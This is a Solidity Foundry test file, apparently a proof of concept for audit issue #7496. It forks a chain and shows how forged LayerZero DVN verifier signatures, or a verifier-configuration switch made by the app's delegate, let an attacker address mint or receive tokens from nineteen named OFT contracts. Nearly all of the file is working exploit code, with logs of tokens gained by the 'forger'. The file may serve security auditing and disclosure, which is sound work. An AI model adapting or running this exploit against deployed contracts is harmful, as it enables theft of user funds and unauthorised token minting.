// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #7496: the weakest route, and whoever may set the verifiers, on nineteen minters, by parithosh:01a25a43-beea
// Run: RPC=<archive node> forge test -vv --match-contract Min7496
contract Min7496 is Lz {
    struct P { uint32 e; uint32 t; bytes c; }
    function go(address app, uint32 eid, address own) internal {
        address who = EP2.delegates(app); emit log_named_address("may set the verifiers", who); emit log_named_uint("its code, bytes", who.code.length); (address lib,) = EP2.getReceiveLibrary(app, eid); T v = T(Oa(app).token()); uint256 s = v.totalSupply();
        address[] memory r = new address[](1); r[0] = own; P[] memory p = new P[](1); p[0] = P(eid, 2, abi.encode(Ul(1, 1, 255, 0, r, new address[](0))));
        bytes memory cd = abi.encodeWithSignature("setConfig(address,address,(uint32,uint32,bytes)[])", app, lib, p); (bool ok,) = address(EP2).call(cd); require(!ok, "a stranger switched them"); emit log("a stranger may not switch the verifiers");
        vm.prank(who); (ok,) = address(EP2).call(cd); require(ok, "switch"); send(app, eid, own, lib, v, s);
    }
    function send(address app, uint32 eid, address own, address lib, T v, uint256 s) internal {
        bytes32 peer = Oa(app).peers(eid); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; bytes32 g = keccak256("pq setter"); bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(1e10)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        vm.prank(own); Lb(lib).verify(hd, ph, 1); Lb(lib).commitVerification(hd, ph); EP2.lzReceive(Or(eid, peer, n), app, g, m, "");
        emit log_named_uint("forger got, whole tokens", v.balanceOf(ME) / 10 ** v.decimals()); require(v.balanceOf(ME) > 0 && v.totalSupply() == s + v.balanceOf(ME), "not minted");
    }
    function oft(address app, uint32 eid, uint64 sd) internal { T v = T(Oa(app).token()); uint256 s = v.totalSupply(); bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), sd); deliver(app, eid, m, true, v); uint256 g = deliver(app, eid, m, false, v); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", v.totalSupply() - s); require(g > 0, "nothing minted"); }
    function test_weak_13a95a22_30416() public { oft(0x13a95a22CeCc185873507813d7DECCC51e5e38b6, 30416, 1e10); }
    function test_weak_058e7b30_30416() public { oft(0x058E7b30200d001130232e8fBfDF900590E0bAA9, 30416, 1e10); }
    function test_weak_968be3f7_30168() public { oft(0x968bE3F7bfeF0F8eDc3c1aD90232EbB0DA0867aA, 30168, 1e10); }
    function test_weak_6fba5157_30416() public { oft(0x6FBa5157f650DE083Bf8ca1B19Cb172dc511843d, 30416, 1e10); }
    function test_weak_c338d75f_30398() public { oft(0xc338D75F175EA57777Ddc3b933bBFa0C1344ad24, 30398, 1e10); }
    function test_weak_8a60e489_30290() public { oft(0x8A60E489004Ca22d775C5F2c657598278d17D9c2, 30290, 1e10); }
    function test_switch_f0187b76_30109() public { go(0xF0187b76be05C1FCAa24f39C0a3aAB4434099c4f, 30109, address(0xBEEF77)); }
    function test_switch_5e5d64ea_30110() public { go(0x5e5D64EA20E932d9031Db75e9329663a68F76185, 30110, address(0xBEEF77)); }
    function test_switch_52c66b5e_30390() public { go(0x52c66B5E7f8Fde20843De900C5C8B4b0F23708A0, 30390, address(0xBEEF77)); }
    function test_switch_901a0209_30243() public { go(0x901a020915bC3577D85d29F68024B4c5E240B8cD, 30243, address(0xBEEF77)); }
    function test_switch_058e7b30_30102() public { go(0x058E7b30200d001130232e8fBfDF900590E0bAA9, 30102, address(0xBEEF77)); }
    function test_switch_34a4fe53_30184() public { go(0x34a4FE5397bf2768189EDe14FE4adAD374B993B8, 30184, address(0xBEEF77)); }
    function test_switch_aa26754d_30102() public { go(0xaa26754dD0C8310cB70F3B66DAeAb52c8cFf3c30, 30102, address(0xBEEF77)); }
    function test_switch_94482429_30102() public { go(0x944824290CC12F31ae18Ef51216A223Ba4063092, 30102, address(0xBEEF77)); }
    function test_switch_bb1e1399_30106() public { go(0xbb1E1399EEE1f577F1B4359224155f5Db39CA084, 30106, address(0xBEEF77)); }
    function test_switch_13a95a22_30102() public { go(0x13a95a22CeCc185873507813d7DECCC51e5e38b6, 30102, address(0xBEEF77)); }
    function test_switch_b714e20a_30110() public { go(0xb714E20A546Ad23d297D333b769495067360Dc65, 30110, address(0xBEEF77)); }
    function test_switch_968be3f7_30102() public { go(0x968bE3F7bfeF0F8eDc3c1aD90232EbB0DA0867aA, 30102, address(0xBEEF77)); }
    function test_switch_6fba5157_30102() public { go(0x6FBa5157f650DE083Bf8ca1B19Cb172dc511843d, 30102, address(0xBEEF77)); }
    function test_switch_71b3eb45_30184() public { go(0x71b3eb452e46193fB7248799156b4E5Ea1A2CFda, 30184, address(0xBEEF77)); }
    function test_switch_4c4d8fc4_30102() public { go(0x4C4d8fC4F42670d491Ca5e6bCeE8A62A9EA585C6, 30102, address(0xBEEF77)); }
    function test_switch_c338d75f_30102() public { go(0xc338D75F175EA57777Ddc3b933bBFa0C1344ad24, 30102, address(0xBEEF77)); }
    function test_switch_8a60e489_30106() public { go(0x8A60E489004Ca22d775C5F2c657598278d17D9c2, 30106, address(0xBEEF77)); }
    function test_switch_fd3ed5b7_30184() public { go(0xFd3Ed5b78d3Ca274DeE9135a07b6De482a1b5725, 30184, address(0xBEEF77)); }
    function test_switch_821128f0_30102() public { go(0x821128f02B7fc4943340a77f3498884cAC243a68, 30102, address(0xBEEF77)); }
}
